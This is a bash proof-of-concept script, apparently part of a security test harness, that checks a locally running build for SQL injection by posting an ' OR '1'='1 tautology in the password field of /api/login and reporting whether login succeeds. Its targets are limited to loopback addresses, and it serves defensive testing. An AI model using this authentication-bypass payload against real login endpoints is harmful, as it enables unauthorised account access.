#!/usr/bin/env bash
# Blue case owasp-002: single-target PoC variant "password_tautology".
# Inject an OR tautology through the password field.
#
# Usage: password_tautology.sh BASE_URL
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Diagnostics go to stderr. Benign PoC only; loopback targets only
# (docs/RULES_OF_ENGAGEMENT.md).
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "variant: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
Q="'"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
PAYLOAD="{\"email\":\"alice@acme.test\",\"password\":\"${Q} OR ${Q}1${Q}=${Q}1\"}"
ATTACK=$(req -X POST "$BASE/api/login" -H 'Content-Type: application/json' -d "$PAYLOAD") || verdict inconclusive
echo "$ATTACK" | grep -q '"message":"login ok"' && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
